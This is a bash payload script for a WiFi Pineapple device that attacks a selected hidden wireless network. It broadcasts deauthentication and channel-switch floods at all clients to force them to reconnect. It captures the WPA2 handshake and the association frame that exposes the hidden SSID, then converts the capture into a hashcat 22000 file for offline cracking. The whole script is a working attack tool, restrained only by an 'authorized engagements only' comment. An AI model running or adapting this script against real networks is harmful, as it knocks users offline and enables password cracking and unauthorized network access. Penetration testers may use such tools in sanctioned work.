#!/bin/bash
# Title: Hidden Network Reauth
# Author: DaGromflomite
# Description: For a HIDDEN access point selected in Recon: lock its channel, flood-reauth all clients (deauth / channel-switch / combined) to force a reconnect, capture the WPA2 handshake AND the association request that decloaks the hidden SSID, convert to a hashcat 22000, and drop it in loot with a confirmation.
# Version: 1.0
#
# Modeled on Hak5's own /root/payloads/recon/access_point/channel-capture payload:
#  - target comes from the Recon selection via _RECON_SELECTED_AP_* env vars
#  - FULL-frame capture uses raw tcpdump on wlan1mon (NOT WIFI_PCAP_START, which is
#    an optimized/filtered capture that can drop the association frame carrying the SSID)
#  - channel locked with PINEAPPLE_EXAMINE_BSSID, released with PINEAPPLE_EXAMINE_RESET
# Authorized engagements only.

# ---- target from the Recon selection ----
bssid="${_RECON_SELECTED_AP_BSSID:-${_RECON_SELECTED_AP_MAC_ADDRESS:-}}"
channel="${_RECON_SELECTED_AP_CHANNEL:-}"
ssid="${_RECON_SELECTED_AP_SSID:-${_RECON_SELECTED_AP_BEACONED_SSID:-Hidden AP}}"
hidden="${_RECON_SELECTED_AP_HIDDEN:-}"
clients="${_RECON_SELECTED_AP_CLIENT_COUNT:-0}"
enc="${_RECON_SELECTED_AP_ENCRYPTION_TYPE:-unknown}"
ssid="${ssid//$'\n'/ }"; ssid="${ssid//$'\r'/ }"; ssid="${ssid//$'\t'/ }"

capture_active=0
channel_locked=0
tcpdump_pid=""
pcap_file=""

fail() { LOG "$1"; ERROR_DIALOG "$1"; exit 1; }

cleanup() {
    if (( capture_active )); then
        if [[ -n "$tcpdump_pid" ]] && kill -0 "$tcpdump_pid" 2>/dev/null; then
            kill -INT "$tcpdump_pid" 2>/dev/null
            wait "$tcpdump_pid" 2>/dev/null
        fi
        capture_active=0
    fi
    if (( channel_locked )); then
        PINEAPPLE_EXAMINE_RESET && channel_locked=0 || LOG "Failed to resume channel hopping"
    fi
}
trap cleanup EXIT
trap 'exit 130' INT
trap 'exit 143' TERM

# ---- must be launched on an AP from Recon ----
if [[ ! "$bssid" =~ ^([[:xdigit:]]{2}:){5}[[:xdigit:]]{2}$ ]] || [[ ! "$channel" =~ ^[0-9]+$ ]]; then
    fail "Select an access point in Recon first (BSSID and channel required)."
fi

# ---- HIDDEN-only gate (value format handled defensively: 1/true/yes/hidden) ----
hl=$(printf '%s' "$hidden" | tr 'A-Z' 'a-z')
case "$hl" in
    1|true|yes|hidden|decloaked) : ;;
    *) PROMPT "This payload is for HIDDEN networks only.
'$ssid' ($bssid) is not flagged hidden - exiting."; exit 0 ;;
esac

# ---- WPA3 is out of capability (deauth rejected by PMF) ----
if printf '%s' "$enc" | grep -qi "wpa3\|sae"; then
    conf=$(CONFIRMATION_DIALOG "Encryption looks like WPA3 ($enc).
Deauth + handshake capture almost always FAILS on WPA3/PMF.
Continue anyway?") || exit 0
    [[ "$conf" == "${DUCKYSCRIPT_USER_CONFIRMED:-1}" ]] || exit 0
fi

# ---- warn if no clients (nothing to reauth = no handshake) ----
if [[ "$clients" =~ ^[0-9]+$ ]] && (( clients == 0 )); then
    conf=$(CONFIRMATION_DIALOG "$ssid shows 0 connected clients.
With no client there is no handshake to force. Continue anyway?") || exit 0
    [[ "$conf" == "${DUCKYSCRIPT_USER_CONFIRMED:-1}" ]] || exit 0
fi

# ---- pick the reauth type ----
csa="Channel-Switch (CSA)"
all="Deauth all clients"
both="Combined (deauth + CSA)"
mode=$(LIST_PICKER "Reauth $ssid ($clients clients)" "$both" "$all" "$csa" "$both") || exit 0

conf=$(CONFIRMATION_DIALOG "Reauth ALL clients on
$ssid ($bssid) ch $channel
mode: $mode ?") || exit 0
[[ "$conf" == "${DUCKYSCRIPT_USER_CONFIRMED:-1}" ]] || exit 0

# ---- need the monitor interface for a full-frame capture ----
[[ -d /sys/class/net/wlan1mon ]] || fail "wlan1mon unavailable. Start Wi-Fi Recon first."
command -v tcpdump >/dev/null 2>&1 || fail "tcpdump is required."
command -v hcxpcapngtool >/dev/null 2>&1 || fail "hcxpcapngtool is required."

# ---- lock the AP's channel (verified pattern from channel-capture) ----
DURATION=35
channel_locked=1
PINEAPPLE_EXAMINE_BSSID "$bssid" "$((DURATION + 10))" || fail "Could not lock the AP channel."

# ---- start FULL capture on the locked channel ----
mkdir -p /root/loot/pcap || fail "Cannot create pcap loot directory."
pcap_file="/root/loot/pcap/hidden_reauth-$(date +%Y%m%d-%H%M%S)-$$.pcap"
( set -o noclobber; : > "$pcap_file" ) || fail "Cannot reserve pcap file."
tcpdump -i wlan1mon -s 0 -U -w "$pcap_file" >/dev/null 2>&1 &
tcpdump_pid=$!
capture_active=1
sleep 1
kill -0 "$tcpdump_pid" 2>/dev/null || fail "Capture failed to start (tcpdump)."
LOG "Capturing full frames on ch $channel -> $pcap_file"

# ---- reauth flood: 3 bursts across the capture window ----
send_reauth() {
    case "$mode" in
        "$csa")  PINEAPPLE_DEAUTH_CLIENT_CSA "$bssid" "$channel" ;;
        "$all")  PINEAPPLE_DEAUTH_CLIENT "$bssid" "FF:FF:FF:FF:FF:FF" "$channel" ;;
        "$both") PINEAPPLE_DEAUTH_CLIENT "$bssid" "FF:FF:FF:FF:FF:FF" "$channel"
                 PINEAPPLE_DEAUTH_CLIENT_CSA "$bssid" "$channel" ;;
    esac
}
for b in 1 2 3; do
    send_reauth; LOG "reauth burst $b/3"; sleep 10
done
sleep 5

# ---- stop capture + unlock ----
cleanup

# ---- convert to hashcat 22000 ----
mkdir -p /root/loot/handshakes
out="/root/loot/handshakes/hidden_reauth-$(date +%Y%m%d-%H%M%S).hc22000"
hcxpcapngtool -o "$out" "$pcap_file" >/dev/null 2>&1

# ---- report (truthful: only claim success if the TARGET'S own SSID-bearing hash is present) ----
tb=$(printf '%s' "$bssid" | tr 'A-Z' 'a-z' | tr -d ':')
total=$(grep -ac '^WPA' "$out" 2>/dev/null); total=${total:-0}
tgt=$(grep -a '^WPA' "$out" 2>/dev/null | awk -F'*' -v b="$tb" 'tolower($4)==b{c++} END{print c+0}')
if [ "$tgt" -gt 0 ]; then
    ALERT "SUCCESS: captured $ssid
$bssid handshake WITH SSID ($tgt line(s)).
22000: $out
pcap:  $pcap_file$([ $((total-tgt)) -gt 0 ] && printf '\n(+%s co-channel line(s) also saved)' "$((total-tgt))")"
elif [ "$total" -gt 0 ]; then
    ALERT "Captured $total handshake line(s) on ch $channel, but NONE for target
$bssid yet. Ensure a client is on it and run again.
Saved: $out"
else
    rm -f "$out" 2>/dev/null
    ALERT "No crackable handshake captured (no SSID/EAPOL).
Confirm a client is connected to $ssid and retry.
Raw pcap kept: $pcap_file"
fi
exit 0
